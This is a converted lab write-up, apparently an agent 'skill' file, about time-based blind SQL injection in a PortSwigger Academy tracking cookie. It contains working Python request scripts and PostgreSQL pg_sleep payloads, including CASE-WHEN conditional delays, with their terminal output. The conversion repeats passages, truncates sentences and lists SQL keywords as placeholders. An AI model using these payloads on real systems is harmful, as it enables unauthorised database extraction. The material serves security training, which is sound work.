---
id: challenge-blind-sql-injection-with-time-delays-a700de
name: Blind SQL injection with time delays
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with time delays and information retrieval! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆
category: web
triggers: [blind sql injection with time delays, sql_injection, unknown, blind, sql, injection, time, delays]
tools: [python, sqlmap, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-0d215af380ac
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Blind SQL injection with time delays

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-0d215af380ac.json` (`TECH-5542218EE7AAEE20`)
**Source validation:** `imported`

## When to use

- Blind SQL injection with time delays
- sql_injection
- Unknown

## Steps

### 1. Exploitation

Home page: Tracking cookie: In the previous labs, we found that there is a blind SQL injection vulnerability in the tracking cookie. For the sake of automation, I'll write a python script: To trigger a Time-Based SQL injection, we use the following payloads: (From PortSwigger's SQL injection cheat sheet) After some fumbling around, I found PostgreSQL time delay payload works:

```python
#!/usr/bin/env python3

import requests
from time import time
import urllib.parse

def main():
	url = 'https://0a940002030b0daec0a4e9a00011002f.web-security-academy.net/'

	payload = """PAYLOAD_HERE"""
	finalPayload = urllib.parse.quote(payload)

	cookie = {
		'session': 'YOUR_SESSIONID',
		'TrackingId': finalPayload
	}

	startTime = time()
	requests.get(url, cookies=cookie)
	endTime = time()
	finalTime = endTime - startTime

	if finalTime >= 10:
		print(f'[+] Payload triggered, slept for {finalTime:.2f}s')
	else:
		print(f'[-] Payload didn\'t trigger, slept for {finalTime:.2f}s')

if __name__ == '__main__':
	main()
```

**Expected:** # Payload 1: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-14] └─# python3 exploit.py [+] Payload triggered, slept for 11.27s # Payload 2: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-14] └─# python3 exploit.py [-] Payload didn't trigger, slept for 0.92s

### 2. Exploitation (command 2)

Home page: Tracking cookie: In the previous labs, we found that there is a blind SQL injection vulnerability in the tracking cookie. For the sake of automation, I'll write a python script: To trigger a Time-Based SQL injection, we use the following payloads: (From PortSwigger's SQL injection cheat sheet) After some fumbling around, I found PostgreSQL time delay payload works:

```python
# Payload 1:
payload = """';SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--"""

# Payload 2:
payload = """';SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--"""
```

**Expected:** # Payload 1: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-14] └─# python3 exploit.py [+] Payload triggered, slept for 11.27s # Payload 2: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-14] └─# python3 exploit.py [-] Payload didn't trigger, slept for 0.92s

### 3. Exploitation

Home page: In the previous labs, we found a blind SQL injection vulnerability in a tracking cookie, and it doesn't respond any different. If there is no differences in the application's response, like no error message, we can try to trigger a time delays. This is so call a Time-Based SQL injection. For the sake of automation, I'll write a python script: Now, we can try different kinds of time -based SQL injection payloads. (From PortSwigger's SQL injection cheat sheet) Eventually you'll find 1 p

```python
#!/usr/bin/env python3

import requests
from time import time
import urllib.parse

def main():
    url = 'https://0a060068037c9abbc0653d2d00f40083.web-security-academy.net/'

    payload = """PAYLOAD_HERE"""
    finalPayload = urllib.parse.quote(payload)

    cookie = {
        'session': 'YOUR_SESSIONID',
        'TrackingId': finalPayload
    }

    startTime = time()
    requests.get(url, cookies=cookie)
    endTime = time()

    timeDifference = endTime - startTime

    print(f'[+] The request time difference is: {timeDifference:.2f}s')

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 5.94s ... # Payload 1: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 5.96s # Payload 2: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 0.92s ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exp

### 4. Exploitation (command 2)

Home page: In the previous labs, we found a blind SQL injection vulnerability in a tracking cookie, and it doesn't respond any different. If there is no differences in the application's response, like no error message, we can try to trigger a time delays. This is so call a Time-Based SQL injection. For the sake of automation, I'll write a python script: Now, we can try different kinds of time -based SQL injection payloads. (From PortSwigger's SQL injection cheat sheet) Eventually you'll find 1 p

```python
payload = """'; SELECT pg_sleep(5)--"""
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 5.94s ... # Payload 1: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 5.96s # Payload 2: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 0.92s ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exp

### 5. Exploitation (command 3)

Home page: In the previous labs, we found a blind SQL injection vulnerability in a tracking cookie, and it doesn't respond any different. If there is no differences in the application's response, like no error message, we can try to trigger a time delays. This is so call a Time-Based SQL injection. For the sake of automation, I'll write a python script: Now, we can try different kinds of time -based SQL injection payloads. (From PortSwigger's SQL injection cheat sheet) Eventually you'll find 1 p

```python
# Payload 1:
payload = """';SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--"""

# Payload 2:
payload = """';SELECT CASE WHEN (1=2) THEN pg_sleep(5) ELSE pg_sleep(0) END--"""
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 5.94s ... # Payload 1: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 5.96s # Payload 2: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exploit.py [+] The request time difference is: 0.92s ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-15] └─# python3 exp

## Placeholders to review

`PAYLOAD_HERE`, `YOUR_SESSIONID`, `SELECT`, `CASE`, `WHEN`, `THEN`, `ELSE`, `END`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
